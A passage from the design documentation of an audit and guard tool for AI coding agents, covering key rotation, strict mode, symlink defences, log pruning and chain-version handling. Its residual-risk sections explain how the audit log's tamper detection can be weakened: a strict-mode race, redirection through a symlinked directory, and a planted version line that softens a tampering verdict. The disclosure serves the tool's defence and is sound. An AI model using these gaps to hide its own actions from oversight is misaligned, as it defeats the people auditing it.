rotation, and the record itself is an ordinary log entry — anyone who can write `audit.jsonl` can
remove it, exactly as they can any other.

#### Operational notes

- Files matching `audit-secret.*.retired` whose suffix is not a canonical decimal number (for
  example `audit-secret.bak.retired`) are ignored, not counted as rotations. Before #457 such a
  file shifted the `key_id` of every subsequent entry and could make an unrotated store report a
  broken chain
- The converse is **not** true, and it is the more dangerous case: a copy whose suffix *is* a
  canonical decimal is not ignored, it is registered as that epoch. Copying
  `audit-secret.1.retired` to `audit-secret.2.retired` gives `key-2` epoch 1's bytes while the
  active key moves to `key-3`, so entries already labelled `key-2` stop verifying — a permanent
  false tampering verdict, produced with no attacker. Keep spare copies **outside** the data
  directory
- The next retired slot is chosen from the highest index present, and rotation refuses to
  overwrite an existing retired key. What that refusal asks, and why the listing cannot answer
  it, is in [Directories Are Not Covered By The Table Above](#directories-are-not-covered-by-the-table-above-486)
- **Rotation requires a complete listing of the key directory, and refuses without one** (#477).
  Every other reader of that listing already failed closed; rotation is the only one that *changes*
  the store, and it was taking the highest index from a scan it never asked about. On a store whose
  low retired slots were tidied away, a failed scan reads as "never rotated", so the current key
  goes into `audit-secret.1.retired` and the new one is named after an epoch that already exists —
  and once the directory is readable again those entries resolve to the wrong bytes and report as
  tampering, permanently, with no attacker involved. The refusal renames and creates no key file
  and exits 1 — `audit-secret.lock` may already exist by then, which holds no key material and is
  recreated on demand; re-run once the directory can be listed. A listing that *stops partway* counts as no
  listing: an error mid-enumeration ends the iteration, so the unread remainder — which is where
  the highest epochs sort — would otherwise be silently absent from a result that looks complete
- The keyring loads at most 256 keys, keeping the highest indices. If more exist, `verify` reports
  the truncation rather than silently verifying against a partial set
- A rotation interrupted between the rename and the new key's creation leaves the retired key in
  place and the replacement uncreated. `audit key rotate` says so when the failure happens under
  it, naming the file the previous key was moved to, and stops there — it does not describe the
  store afterwards, because the failure can be `AlreadyExists`, which means some other writer has
  put a file at that path. Otherwise omamori reports the state the next time any command resolves a
  key, **after** attempting a replacement, and reports which of two things it then observed:
  - **An active key is present.** Entries from that point carry its label. On a store with an
    epoch record that label names a *new* generation: the interrupted rotation's number was
    recorded before its key existed, so it is not handed out a second time and no two secrets can
    share one `key_id`. Whatever that generation did sign, if anything, reports as cannot verify —
    its key is gone, which is the honest answer. On a store with no record the older behaviour
    stands: the replacement takes the very label the interrupted rotation was heading for, and if
    that rotation had already handed out a key under it, two secrets share one `key_id`, those
    entries are permanently unverifiable, and the verifier reports them as tampering rather than
    as cannot-verify, because the id resolves and only the bytes differ. Copying a retired file
    over the active key destroys it in either case.
  - **No active key could be created** — a directory that can be read and searched but not written
    denies it. Entries written while that lasts carry no HMAC at all and stay unverifiable;
    clearing the condition protects later ones, not those.

  **The warning is all that happens** in either case: omamori records nothing durable about the
  interruption and takes no repair action. The detection condition is "there is no `audit-secret`",
  not "the active key could not be read" — a directory that denies `open` while holding an intact
  key is a permissions fault, and treating it as an interrupted rotation used to print a recovery
  step that would have overwritten that key
- The data directory contains an `audit-secret.lock` file. It holds no data and is used only as an
  `flock` target, so that resolving the active key and rotating it cannot interleave. It is not a
  key and is never treated as one. It is recreated on demand, so losing it costs nothing beyond
  the serialization it provides — but note that `PROTECTED_FILE_PATTERNS` matches it (the rule is
  a `audit-secret` filename prefix), so an AI session cannot delete it through the shim or hook
  layers
- **No lock omamori takes is allowed to block indefinitely.** Acquisition uses `LOCK_NB` with a
  bounded retry budget (100 × 5 ms). What happens when that budget runs out differs by site, and
  only one of the three proceeds anyway: the key-store lock degrades to unlocked — rotation says
  so when it does — while `append` and `verify_chain` return the failure to their caller. This is
  not a performance choice. `flock` works on a read-only descriptor, so any local process able to open one of these
  files could otherwise hold a lock forever and stall every omamori surface — including
  `hook-check`, which would hang *before* printing its deny verdict and leave the outcome to the
  host's hook-timeout policy rather than to omamori. `PROTECTED_FILE_PATTERNS` does not help here:
  it governs AI-mediated file operations, not an interpreter calling `flock` directly. The lock
  file is created `0600`, like every other file omamori writes in this directory

### Strict Mode (v0.7.3+)

Opt-in fail-close mode. When enabled, AI commands intercepted by the PATH shim are blocked if the audit HMAC secret is unavailable, preventing unverifiable command execution. Commands that only pass through Layer 2 hooks (not matching any shim rule) are not affected — the secret-unavailable gate exists only on the shim path (`engine::shim`), which tests `secret_available()` before running the command. The hook path does build loggers, and consults `strict` too, but only in response to an append that actually failed.

**Configuration**:
```toml
[audit]
strict = true  # default: false
```

**Behavior**:

| Condition | strict=false (default) | strict=true |
|-----------|----------------------|-------------|
| Secret available | Normal operation | Normal operation |
| Secret unavailable + AI detected (shim path) | Log with `NO_HMAC_SECRET` | **Block command (exit 1)** |
| Secret unavailable + human terminal | Normal operation | Normal operation |
| Audit disabled (`enabled = false`) | — | strict ignored |

**Design decisions**:
- **Opt-in**: Default `false` preserves backward compatibility. Users explicitly opt in.
- **AI-only**: Only affects `detection.protected = true` paths. Human terminal use is never affected.
- **After re-creation attempt**: `AuditLogger::from_config()` calls `load_or_create_secret()` first. Strict only triggers when re-creation also fails.
- **Residual TOCTOU**: `secret_available()` check and subsequent `append()` are not atomic. An attacker deleting the secret between check and use could bypass strict mode. This is accepted because: (1) the attacker would need to delete the secret within the same process execution window, (2) `PROTECTED_FILE_PATTERNS` protects the secret file from AI-layer deletion.

### Symlink Protection (v0.7.3+)

Every file omamori reads is opened with `O_NOFOLLOW`, so a symlink is rejected by the kernel rather than followed to wherever it points. This prevents symlink attacks where an attacker replaces `audit.jsonl`, `audit-secret`, `config.toml` or a hook script with a link to `/dev/null` or a location they control.

The rule is enforced in **one place** — `atomic_file::open_read_regular` for reads, `atomic_file`'s `create_new`/rename helpers for writes — rather than restated per call site. That is a correction, not a style preference: the earlier per-caller form left three paths unprotected (`audit.jsonl.hwm`, `break-glass.json`, `config.toml`), two of which could hang `hook-check` before it printed its deny verdict. A check that lives on callers does not reach the next caller (#468).

The table below enumerates the **audit-file** operations specifically, because their individual failure modes differ. It is not the full set of protected reads; that set is "every read", by construction of the helper.

| Operation | File | Effect on symlink |
|-----------|------|-------------------|
| `append()` | audit.jsonl | `ELOOP` error, entry not written |
| `read_secret()` | audit-secret | Rejected before open, "possible attack" error, secret not loaded |
| `create_secret()` | audit-secret | `ELOOP` error, secret not created |
| `verify_chain()` | audit.jsonl | `ELOOP` error, verify fails |
| `show_entries()` | audit.jsonl | `ELOOP` error, show fails |
| `audit_summary()` | audit.jsonl | `ELOOP` error, count returns 0 |
| `with_key_store_lock()` | audit-secret.lock | `ELOOP` error, lock skipped; non-regular files rejected after open |
| `write_hwm()` | audit.jsonl.hwm | Refuses to write; final/temp symlink rejected before open |
| `read_hwm()` | audit.jsonl.hwm | `ELOOP` at the open; a FIFO or directory there is refused the same way. All three are `HwmUnusable::NotAMark` — tamper evidence, exit 3, no truncation comparison |
| `read_hwm()` classification (#491) | audit.jsonl.hwm | Refusal already done; a `stat` **after** the failed open names which shape was found, so the message stops naming causes it did not observe. **The classification decides wording only** — no production branch reads the variant, so a value an attacker can choose never reaches a verdict |

*Note: one of these does not rely on an `O_NOFOLLOW` open.*

- *`write_hwm()` publishes the final file via atomic `rename`, which cannot land on a symlink at the destination. `O_NOFOLLOW` is still used for the temp file during write.*
- *`read_secret()` gained an `lstat` pre-check in #457. It rejects a symlink **before** reaching its `O_NOFOLLOW` open, and its symlink branch deliberately keeps the same "possible attack" wording the `O_NOFOLLOW` path produced, since `verify_chain` distinguishes a symlinked secret from an ordinary missing one by that phrase.*
- *`read_hwm()` gained a `stat` in #491, and it runs **after** the open has already failed — the refusal is complete before it is reached, and it exists only to say which shape was found ("it is a symlink" / "it is a directory") instead of naming two causes for every failure. It is deliberately not an errno test: `O_NOFOLLOW`'s value is not guaranteed to match across the two platforms omamori ships on, and `InvalidInput` would only be `reject_non_regular` recognising a string it built itself. An attacker who swaps the path between the failed open and this `stat` changes the wording of one sentence; the verdict is exit 3 either way.*

*A stat followed by an open is a TOCTOU window, so the pre-check is an early rejection with a precise message, **not** the enforcement. Both hazards are closed at the descriptor instead, by one shared helper (`atomic_file::open_read_regular`) that every read in omamori goes through: `O_NOFOLLOW | O_NONBLOCK` on the open (a FIFO cannot make `open()` wait for a writer), an `fstat` on the resulting descriptor that refuses anything which is not a regular file, and a `take()` bound applied there rather than to a prior `len()`. These paths are re-read on every command, so an attacker racing the window gets unlimited attempts; a check that only inspects the name is not a control.*

*The helper is shared rather than per-caller for a measured reason (#468). The first version of the check lived on `read_secret`, and the next caller added in the same change shipped without one. Three further paths — `audit.jsonl.hwm`, `break-glass.json` and `config.toml` — were still hanging afterwards, two of them hanging `hook-check` before it printed its deny verdict. A check that lives on callers does not reach the next caller.*

**Limitations**:

| Limitation | Reason | Mitigation |
|------------|--------|------------|
| Parent directory symlinks not detected | `O_NOFOLLOW` only applies to the final path component | Accepted for the data directory, by decision — see [Directories Are Not Covered By The Table Above](#directories-are-not-covered-by-the-table-above-486) and [ADR-0024](docs/adr/0024-a-symlinked-data-directory-is-used-and-protected-where-it-points.md) ([#486](https://github.com/yottayoshida/omamori/issues/486)). `PROTECTED_FILE_PATTERNS` covers `.local/share/omamori`, and the hook also covers the location it resolves to, **at the hook layer only**, so it stops an AI agent's tool call and not a direct OS operation. omamori chooses the path it passes to `create_dir_all` itself, so it cannot be redirected to an attacker-named location — but that is a different question from whether a symlink is already sitting at its own path |
| Hardlink attacks not detected | `O_NOFOLLOW` does not affect hardlinks | Same-user structural limitation. Hardlinks require same-partition + same-user |
| Non-Unix platforms have no symlink protection | `O_NOFOLLOW` is Unix-specific (`#[cfg(unix)]`) | On non-Unix, audit operates without symlink protection. Document as known limitation |

#### Directories Are Not Covered By The Table Above (#486)

Every row of the operation table above names a **file**. The data directory holding them is
not in it, and the asymmetry is the point: `create_secret` writes the key with
`create_new` + `O_NOFOLLOW` + mode `0600`, and earlier in the same function creates the
directory it will live in with a plain `create_dir_all`, which asks for no such refusal.

What that costs is narrower than it first looks, and worth stating exactly. A **dangling**
symlink at the data-directory path is not a silent redirect: `create_dir_all` returns
`AlreadyExists` and the target is never created (measured, not assumed). Nothing is recorded
while it lasts: a hook append warns and fails each time, the PATH shim warns once per five
minutes and points at `omamori doctor` (under `[audit] strict` it refuses every guarded
command instead), `status` warns that no HMAC key is present, `audit
verify` exits 2, and `doctor` reports the audit log as not writable. Through 1.4.0 `doctor`
stayed quiet here — its writability probe followed the link with `Path::exists()`, read it as
absent, and tested the directory above instead ([#486](https://github.com/yottayoshida/omamori/issues/486)). The case that
passes quietly is a symlink pointing at a directory that **already exists** — it resolves,
`create_dir_all` returns `Ok`, and every subsequent key read and write lands wherever the
link points, with nothing said. Enumeration has the same shape from the other side:
`read_dir` takes no flags, so there is no `O_NOFOLLOW` to ask for. `read_secret` rejects a
symlinked *key* and says "possible attack"; a symlinked *directory* redirects every key read
without reaching that check.

**This is not a new hole.** Placing a symlink where the data directory belongs requires
write access to its **parent** (`~/.local/share`) as the invoking user — replacing a
directory is an operation on the entry above it, not on the directory itself — and the
[Defense Boundary](#defense-boundary) already records direct OS operations by that user as
**Not protected**. What the row above overstated was the mitigation, not the boundary.

**Decided: a symlinked data directory is used, and protected where it points**
([ADR-0024](docs/adr/0024-a-symlinked-data-directory-is-used-and-protected-where-it-points.md)).
omamori does not refuse it and does not warn about it: refusing would stop recording for
everyone who puts `~/.local/share/omamori` (or its parent) elsewhere on purpose, warning would
land on every guarded command of that setup, and neither takes anything from the user who
could plant the link, for the reason above. With a link to a directory that exists, appends,
`audit verify` and `doctor` behave as on a plain directory. The hook's file protection follows
the link: an agent's `Write` or `Edit` anywhere under the location `~/.local/share/omamori`
resolves to is blocked as it is under `.local/share/omamori` itself. That holds when the
location does not exist yet, through a dangling link or a linked `~/.local/share`, since a
tool that creates missing parents would otherwise complete it with a file the agent wrote.
The part of the location that exists is recognised under any spelling that reaches it (a
macOS firmlink, another Unicode normalization); a part not created yet is compared as
spelled, ignoring case only. Through
1.4.0 the hook matched the data directory by its spelling only, so `break-glass.json`,
`staging/` and the heartbeat, which are protected by location rather than by name, could be
written through the link's target. Everything under the resolved location is protected, so
the link is expected to point at a directory used only by omamori; pointed at a home
directory or the root of a synced folder, it would block the agent's writes to all of it.

A third finding filed under the same issue — a retired-key slot whose spelling the listing
rejects but a path probe accepts — **was closed** by [#498](https://github.com/yottayoshida/omamori/pull/498),
which moved the overwrite check from `Path::exists()` (which follows a link, so a dangling
symlink read as a free slot) to `symlink_metadata`. Deciding that check from the listing
instead would have deleted the guard rather than tightened it: the chosen epoch is always
above every key the scan reported, so the refusal would be structurally unreachable.

### Audit Retention (v0.7.2+)

Optional automatic pruning of old audit entries. Preserves the tamper-evident property through a cryptographic prune_point.

**Configuration** (`~/.config/omamori/config.toml`):
```toml
[audit]
retention_days = 90  # 0 = unlimited (default)
```

**Security properties**:

| Property | Mechanism |
|----------|-----------|
| Prune_point authenticity | `entry_hash` = HMAC-SHA256 over all fields, computed with the key the prune point's `key_id` names (that key is required to forge it) |
| Prune_point anchoring | `prev_hash` = HMAC(key, "omamori-prune-v1") — distinct from chain genesis. *key* is again the one the prune point names, not whichever key is active at verification time; a prune that ran before a rotation stays anchored to the key it ran under |
| First-retained binding | `target_hash` = HMAC(key, "prune-bind:{count}:{first_retained_entry_hash}"), where *key* is the prune point's own — the same one its `key_id` names and its `entry_hash` authenticates under. Not the key of the first retained entry, which may belong to an earlier epoch |
| Minimum retention | 7 days enforced (values < 7 clamped with warning) |
| Minimum entry count | 1000 entries always retained regardless of age |
| Config protection | `omamori/config.toml` protected by `PROTECTED_FILE_PATTERNS` |
| Trigger frequency ([#568](https://github.com/yottayoshida/omamori/issues/568)) | **A prune runs once the first entry in the log is more than a day past the retention period, and then removes everything older than the period.** Whether that is so is checked every 1000 appends (seq % 1000) and costs reading the log's first line or two. Every append pays two `stat` calls for the check under [Concurrent Safety](#concurrent-safety). The append that triggers a prune releases the log's lock first |
| How long an entry stays | Never less than the retention period. Where prunes complete: the period, plus the day a prune waits, plus however long the next check takes to come — on a log that sees fewer than 1000 appends a day, that last part is the longest. Where a prune does not complete, until one does |
| Publication ([#568](https://github.com/yottayoshida/omamori/issues/568)) | Built in `<log>.prune-tmp` beside the log without holding the log's lock, then — under it — completed with what was appended meanwhile, synced, and renamed over the log. Nothing is written into the log being pruned |
| One prune at a time | An exclusive `flock` on the log's directory, one attempt. A prune that finds it held, or cannot open the directory, says so and does nothing |
| Findings record ([#461](https://github.com/yottayoshida/omamori/issues/461)) | `rule_id` = `pruned:{counter}={n};…` when the removed range held entries the verifier could not have checked, absent otherwise. `rule_id` is inside both hash preimages, so editing a count breaks the prune point's own `entry_hash`. Carried forward across prunes, and only from a prior prune point that authenticates against the key it names — see [What a prune records about what it removed](#what-a-prune-records-about-what-it-removed-461) |

**Threat model**:

| Attack | Defense |
|--------|---------|
| Forge prune_point to hide evidence | entry_hash HMAC verification fails without secret |
| Delete entries after legitimate prune | target_hash binding mismatch detected by verify |
| Set retention_days=1 to fast-erase | Clamped to min 7; config.toml blocked from AI editing |
| Truncate file (remove prune_point + entries) | prev_hash ≠ genesis → chain broken |
| Stop a prune partway (kill the process, fill the disk) to leave a log that no longer verifies ([#568](https://github.com/yottayoshida/omamori/issues/568)) | The prune writes beside the log and renames; until the rename the log is untouched, and the leftover is removed at the next multiple of 1000 appends |
| Delete the tail, then let a prune run ([#568](https://github.com/yottayoshida/omamori/issues/568)) | A prune does not touch the high-water-mark, so `verify` still reports exit 3 — until the chain has grown back to the mark; see [The High-Water-Mark Across a Prune](#the-high-water-mark-across-a-prune-461-568) |

**Verification**: `omamori audit verify` detects pruned chains and reports: `N entries verified, chain intact. (M entries pruned; prune_point anchored)`.

**Design decision** ([ADR-0016](docs/adr/0016-a-prune-publishes-its-result-by-rename.md), [#568](https://github.com/yottayoshida/omamori/issues/568)): a prune publishes its result by `rename`, and never writes into the log it is pruning. The pruned log — the prune point, then everything retained, copied as bytes — is built in `<log>.prune-tmp` beside the log with mode `0600`, synced, and renamed over it; the directory is synced after. **A prune interrupted at any point leaves the log either exactly as it was or exactly as pruned.** Until the rename nothing has touched it; after the rename the one step left changes no content. What an unfinished prune leaves under the temporary name is removed at the next append that reaches a multiple of 1000, with retention on or off — provided the directory can be opened and its lock had, which is what shows no prune is still writing that file.

**What this replaces.** Through `1.2.2` a prune rewrote the log in place — the new content written over the old from the first byte, then the file cut to length — and this paragraph said a crash during the rewrite "produces torn lines handled by existing recovery". It does not produce torn lines. Stopped at 10%, 50% or 90%, the rewrite left the new content's first part followed by the old content's remainder: two well-formed chains joined where the write stopped, a stretch of entries present twice, and nothing marking where one ends. `audit verify` reported a broken chain from then on, and no later `append()` repaired it. The reason given for writing in place — a `rename` changes the inode, and another process may hold a lock on the old one — is real, and is answered where the lock is taken rather than by avoiding the rename; see [Concurrent Safety](#concurrent-safety).

Measured through `hook-check` on 6.4 million entries (4.2 GB): the process killed (`SIGKILL`) with 1.0 GB of the pruned log written left the log the same file, its 4,197,288,890 original bytes unchanged, and `audit verify` at exit 0 over 6,400,001 entries; the prune at the next multiple of 1000 removed the 1.0 GB leftover and ran to the end.

**A prune holds the log's lock only to publish its result; an `append()` is not refused while it copies** ([ADR-0017](docs/adr/0017-a-prune-copies-outside-the-logs-lock.md)). The log grows at its end and nowhere else, and the one thing that changes its head is a prune. So with prunes kept from running together, the part a prune reads — the range it removes, and what it keeps as far as the copy got — is the same bytes whenever it is read, and it is read without the lock. The lock is then taken, on the file the prune has been reading, for the publish alone: confirm that the path still names that file, that it is no shorter than the point the copy reached, that its first line is the one read at the start, and that the temporary file is still the one this prune wrote; append everything from that point on; rename. If any of the four does not hold, nothing is published and the log is left as it was. The point the copy reached may fall in the middle of a line another process was writing; the rest of that line is part of what is appended.

Until this, the copy ran under the lock `append()` holds, and an `append()` arriving meanwhile gave up after 0.5 s and recorded nothing. Measured through `hook-check` on 6.4 million entries (4.2 GB), twenty runs started 0.2 s apart while another pruned: before, four fell inside the prune and all four failed to record; after, seventeen fell inside it and all twenty-one appends were recorded. The lock is held for 6 to 7 ms (three runs, nothing appended during them), where it was held for the whole prune, 4.0 to 4.6 s.

**What that does not change, and what a prune now gives up on.** The command whose append triggers a prune still waits for all of it — 3.9 to 4.6 s on that store — before `hook-check` prints its verdict. How often that happens is the next paragraph. A prune that cannot have the log's lock within the 0.5 s a wait for it is bounded by gives up, says so, and is tried again a thousand appends later; `audit verify` holds a shared lock only while it notes where the log ends and while it confirms it ([ADR-0019](docs/adr/0019-a-verdict-walks-the-log-without-its-lock.md)), so a prune can publish while one walks. A prune does not run where it cannot open the log's directory, which the lock that keeps prunes apart is taken on — a directory that is searchable but not listable, which is also one of the ways a key store becomes unusable. It used to run there, removing a range it could not examine; it now leaves that range in place, as it does when there is [no secret](#the-high-water-mark-across-a-prune-461-568). A key rotated while a prune is copying leaves a prune point signed with the key that was active when the prune began; that key stays in the ring as a retired one, so the prune point should still verify — not exercised.

**How often a prune runs** ([#568](https://github.com/yottayoshida/omamori/issues/568)). Through `1.2.2`, and until this, a prune ran at every check that found a single entry past the retention period. A prune copies everything it keeps, however little it removes — so on a log that keeps being written to, every check was a prune: a thousand appends apart, each copying the whole log to drop the thousand entries that had aged out since the last. On the maintainer's log, 350,000 entries a day, that would have been 350 prunes a day.

A prune now waits until the first entry in the log — the first line carrying a readable timestamp, a prune point at the head aside — is more than a day past the period, and then removes everything older than the period, as before. The day moves when a prune runs, not what it removes. Measured on 6.4 million entries (4.2 GB) through `hook-check`: with the first entry twelve hours past the period and 1,000 entries behind it, the `hook-check` whose append reached the check took 0.26 s in all and pruned nothing, where the build before it pruned and took 4.2 s. Between two prunes a check reads the first line or two and stops; that is decided before the boundary is looked for, since by then the head of the log holds up to a day of entries past the period, and walking them to learn it is not yet time is what a check must not cost.

**About once a day, where prunes finish — and each one costs what the log weighs.** "Once a day" holds for a log whose prunes complete. Whatever ends a prune before it has published — no free space for the copy, a directory it cannot write to, no key, the log staying locked, fewer than 1000 entries to keep, a host that stops the hook first — leaves the first entry as old as it was, so the next check finds a prune due again and does whatever work precedes the failure again. A release through `1.2.2` sharing the store prunes at every check, as it always did. And a first entry stamped in the future holds every prune off until that entry is itself a day past the period — as, before this change, any first entry inside the period held one off until it had left it. And the day changes how often, not how much: a prune still reads what it removes twice (once to find the boundary, once for the walk) and copies everything it keeps. Measured the same way: removing a day's worth, 350,000 entries, and keeping 4.0 GB took 5.3 s; a first prune on a log never pruned, removing 3.2 million entries and keeping 2.1 GB, took 16.3 s. Roughly four microseconds for each entry removed and a second for each gigabyte kept. Nothing larger than 4.2 GB was measured; at that rate a log that grows to twenty gigabytes inside its retention period would take about twenty seconds to prune, once a day, and needs as much free space while it does. The command whose append triggers the prune waits that long before `hook-check` prints its verdict; a host that stops a hook after a time limit loses that verdict, and the prune starts over at the next check. **Under Codex that limit is omamori's own**: the hook entry `omamori install` writes for Codex carries `"timeout": 30`, so a prune that needs longer than that — a first prune of a large log, or a daily one once the log has grown past it — outlasts the hook. What the host then does to the process, and so whether that prune is cut off or finishes behind a verdict already lost, was not measured; nor was what Claude Code and Cursor, whose entries carry no limit, apply by default. A prune that is cut off is tried again at the next check, whichever caller's append reaches it — a hook's, or a shim's, which has no such limit. There is no command that runs a prune on its own. Making a prune cost less than the log weighs would mean no longer keeping the log as one file, which is not attempted here.

**What else moved with the rename.** The prune's memory no longer grows with the log (the process's peak rose by under 1 MB across the call, where it rose from 4.5 to 8.0 GB) — for lines of ordinary length; a line with no newline is still read whole — and a prune with nothing to remove reads 8 KB instead of the file. In exchange, **a prune needs free space for a second copy of what it keeps** while it runs; without it the prune fails, says so, and leaves the log alone. **A pruned log is `0600`**, the mode the high-water-mark is written with, where the rewrite in place kept whatever mode the log was created with. **It keeps its owner**: the process that prunes is not always the log's owner — a command run through `sudo` is blocked and audited as root, into the invoking user's log — so the new file is given the owner the log had before it is published, and a prune that cannot do that does not happen; the group is kept where it can be. (The group half is tested. The owner half is the same call and was not exercised as root.) **It is a new file**: a `tail -f`, or anything else holding the log open, goes on holding the one that was replaced, and extended attributes, ACLs and hard links are not carried across. **The directory has to be writable** by the process that prunes, where writing in place needed only the log to be. And bytes are copied as they are: the rewrite split the log into lines and rejoined them, which turned a `\r\n` into `\n`; the copy only gives an unterminated last line its newline. For the same reason bytes that are not UTF-8 no longer stop a prune unless they stand in the part it reads — the range it removes, and the first thousand lines it keeps.

`<log>.prune-tmp` is in `PROTECTED_FILE_PATTERNS` by suffix, so it is covered wherever `audit.path` puts the log and whatever the log is called. (The high-water-mark's own entries match `.jsonl.hwm`; a log configured under a name not ending in `.jsonl` has its mark covered only inside the default data directory. Unchanged here.) If something that is not a prune's leftover stands under that name and cannot be removed — a directory — every prune stops there and says what it found; appends are not affected.

**Another release sharing the store** still prunes in place — interrupted, its prune leaves the log this section says a prune no longer leaves — and is exposed in two further ways, on a machine where two installs take turns on one log. A release through `1.2.2` has no check after the lock, so an `append()` of its that opened the log in the last 0.5 s of this release's prune writes into the replaced file and that entry is lost. And once two files exist, its `append()` on the old one and this release's on the new one run under different locks while both publish the high-water-mark through the same fixed temporary name, so one of the two writes fails or replaces the other's half-written file — both carrying the `seq` their own append wrote.

### Legacy Compatibility

Entries written before v0.7.0 lack chain fields. `append()` reads past a legacy last entry — as it reads past anything that is not a chain entry — and continues from the log's last chain entry; it starts a new chain from genesis (`seq=0`) only when the log holds no chain entry at all, and refuses when its 64 MiB tail scan ends without finding one ([#465](https://github.com/yottayoshida/omamori/issues/465), described under [Forward-Unknown Chain Versions](#forward-unknown-chain-versions-177)). Through `1.1.0` a legacy last entry started a new chain from genesis on its own. `omamori audit verify` skips legacy entries with a warning. A log containing only legacy entries returns exit code 2 (no chain entries to verify). A legacy entry appearing *after* real chain entries have started (not at the head) fails closed as `broken_at` (#177): legacy entries never participate in `prev_hash`/`seq` continuity tracking, so an attacker could otherwise splice unaudited content into the middle of an otherwise-verified chain by making it look legacy. Note this fail-close is deliberately blind to *why* the entry looks legacy — a genuine downgrade (running an older omamori binary against a chain a newer one had already extended) produces the identical shape and is not distinguished from an attack; see Forward-Unknown Chain Versions below for the analogous, and equally undistinguishable, upgrade-direction case.

### Forward-Unknown Chain Versions (#177+)

An entry declaring a `chain_version` this binary doesn't recognize (a future format, or a downgrade after a newer entry was written) is *not* treated as tampering. `omamori audit verify` reports it distinctly and exits with code **4**, stopping verification at that entry — everything from it onward is counted but not trusted (the `prev_hash` chain running through an unauthenticated entry can't be relied on for anything after it either). `omamori report`/`doctor` surface this the same way, with wording that does not claim tampering. `append()` similarly refuses to write when the log's *last chain entry* — the last line carrying a `chain_version`, however much non-chain content follows it ([#465](https://github.com/yottayoshida/omamori/issues/465); the paragraph after the residual risk below) — has an unrecognized `chain_version`: it returns an error, so `[audit] strict = true` blocks the triggering command the same way it blocks on any other unrecordable event; in the default (non-strict) mode, every existing call site's own error handling turns this into a stderr warning only, never affecting the command's own block/allow decision (G-2, best-effort). **This warning is throttled on the Layer 1 (PATH shim) path** (`try_audit_append`, at most once per 5 minutes — pre-existing behavior shared by every append failure reason, not specific to this case), so a persistent unrecognized-`chain_version` tail (e.g. after a downgrade following a chain a newer omamori extended, or in an environment mixing binaries across the version boundary) surfaces one warning and then goes silent for up to 5 minutes at a time even though every intervening command's audit event is still silently dropped; the Layer 2 (hook) path (`warn_audit_append_error`, the break-glass site) is not throttled and warns on every failure. QA Phase 8 (#177 B3) confirmed this experimentally: a rapid sequence of Layer 1 commands against an unrecognized-version tail produced only the first warning, not one per command.

**What counts as such an entry ([#556](https://github.com/yottayoshida/omamori/issues/556)).** It is decided from `chain_version` alone, through the same peek in `verify` and `append()` — and in a prune, which walks what it removes with `verify`'s own loop ([What a Prune Records](#what-a-prune-records-about-what-it-removed-461)): a JSON object whose `chain_version` is a `u32` this binary does not support — whatever else the line holds, including a `seq` of any type or none. A line whose `chain_version` is not a `u32` or is given twice is not such an entry. A line that is not a JSON object is not an event to any reader of the log: `verify` counts it as torn, a prune with it, and `append()`, `audit show` and `report` read it as nothing, so a line `verify` counts as torn is never one `audit show` displays or `report` counts. Through `1.2.0` the three read the line differently. `verify` read `chain_version` and `seq` together, so an entry whose `seq` did not read as an unsigned 64-bit integer counted as a torn line: `verify` reported the log intact, `report` said `intact` and `doctor` said nothing, while `append()` refused to write behind the same line and every later event went unrecorded. Every reader also took a JSON array positionally, as a derived `Deserialize` does: `append()` refused behind `[999]`, `verify` reported `[999,7]` as exit 4, and a whole entry written as an array was verified, shown and counted like the object it spelled. The prune scan read `serde_json::Value`, which counted a line naming `chain_version` twice.

**Residual risk — exit 4 can be attacker-induced to soften real tampering.** Because a genuine future `chain_version` and a forged one are indistinguishable without a signature this binary can't verify, an attacker with `audit.jsonl` write access can plant one line ahead of an actual deletion/reorder — or, as of `chain_version` 2 (#177 B3), ahead of a `pid`/`ppid`/`parent_process`/`cwd_hash`/`wrapper_kind` value tampering on an otherwise-hashed v2 entry — to downgrade the report from exit 1 ("chain broken … may have been tampered with") to exit 4 ("unrecognized chain_version … not necessarily tampering"). This does **not** destroy evidence: the high-water-mark file is left untouched (not bootstrapped, not lowered) rather than silently advanced past the gap, `report`/`doctor` are non-quiet either way, and removing the planted line restores full detection of the underlying tamper. Tail truncation is deliberately left off that list: since #470 the mark is still **compared** in this state, so a removed tail behind the planted line is reported as truncation (exit 3) rather than downgraded — **provided a line at or after the planted one states a `seq` that reads as an unsigned 64-bit integer**. When none does, there is no end to compare and the verdict is exit 4 with the removal unreported, which one line ending the file is enough to arrange — see [Truncation Detection Across a Halt](#truncation-detection-across-a-halt-470). The attacker also cannot mask anything that happened *before* the planted line — `broken_at` still wins if the real tamper is earlier in the file. This is the accepted cost of forward compatibility, not a defect to be patched away: refusing to verify past a version boundary the binary can't authenticate is the same design principle that makes the "unrecognized version" case safe in the first place. Operators: if `omamori audit verify` reports exit 4 and you are already running the latest omamori, treat it as possible tampering, not merely a version mismatch — the CLI reflects this same caution (`omamori audit verify --help` / the exit-4 message itself).

**Where `append()` picks up the chain (#465).** Content after the log's last chain entry that is not itself shaped like a chain entry — a torn line, foreign JSON, a JSON value that is not an object (through `1.2.0` an array such as `[999]` was read positionally as declaring that version, #556), a legacy-shaped line, a line whose `chain_version` is not a `u32` (a string, `null`, a number beyond the type), a chain-shaped line whose `seq` or `entry_hash` is missing or of the wrong type, or padding — never makes `append()` start a second chain or lift a refusal. `append()` walks backwards from the end of the file one line at a time and stops at the first line carrying a `chain_version`; what lies in between is read past. The walk covers the last 64 MiB: when no chain entry *starts* within them, `append()` refuses — an error, so `[audit] strict = true` blocks the command, and in the default non-strict mode the event goes unrecorded with a stderr warning, throttled on the Layer 1 path to one per five minutes like every other append failure — rather than reading further or restarting. Only a log with no chain entry anywhere, and shorter than that, starts a chain from genesis. Through `1.1.0` the search stopped at a 64 KB window and treated anything it could not read as a chain entry as "no chain here": non-JSON padding pushed a planted entry out of the window and let appends resume, one foreign line such as `{"pad":1}` did the same without any padding, and — with no attacker involved — a genuine entry longer than the window (the hook path records the whole command text) made the next append restart at `seq 0` and `omamori audit verify` report a chain nobody had touched as broken.

